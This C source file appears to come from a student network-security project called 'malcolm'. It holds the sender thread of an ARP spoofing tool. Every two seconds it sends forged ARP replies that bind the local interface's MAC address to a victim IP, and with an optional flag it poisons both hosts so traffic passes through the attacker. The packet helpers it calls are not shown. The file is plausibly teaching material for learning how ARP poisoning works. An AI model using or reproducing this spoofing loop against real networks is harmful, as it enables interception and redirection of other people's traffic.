#include "malcolm.h"

#include <linux/if_ether.h> // ETH_ALEN

#include <stddef.h> // NULL
#include <stdio.h> // printf()
#include <string.h> // memcpy()
#include <unistd.h> // sleep()

#define ARP_SEND_INTERVAL 2

static void send_and_log(t_malcolm *ctx, t_target *spoofer, t_target *target)
{
	t_packet packet;

	packet = build_packet(spoofer, target);
	if (send_packet(ctx, &packet))
		printf("Failed to send ARP reply\n");
	else
		printf("ARP reply sent\n");
}

void *arp_sender(void *arg)
{
	t_malcolm *ctx;
	t_target spoof_as_src = {0};
	t_target spoof_as_dest = {0};

	ctx = (t_malcolm *)arg;

	memcpy(spoof_as_src.mac, ctx->ifmac, ETH_ALEN);
	spoof_as_src.ip = ctx->args.src.ip;

	memcpy(spoof_as_dest.mac, ctx->ifmac, ETH_ALEN);
	spoof_as_dest.ip = ctx->args.dest.ip;

	while (g_running) {
		send_and_log(ctx, &spoof_as_src, &ctx->args.dest);
	
		if (ctx->args.flags & FLAG_BIDIRECTIONAL)
			send_and_log(ctx, &spoof_as_dest, &ctx->args.src);

		sleep(ARP_SEND_INTERVAL);
	}

	return (NULL);
}
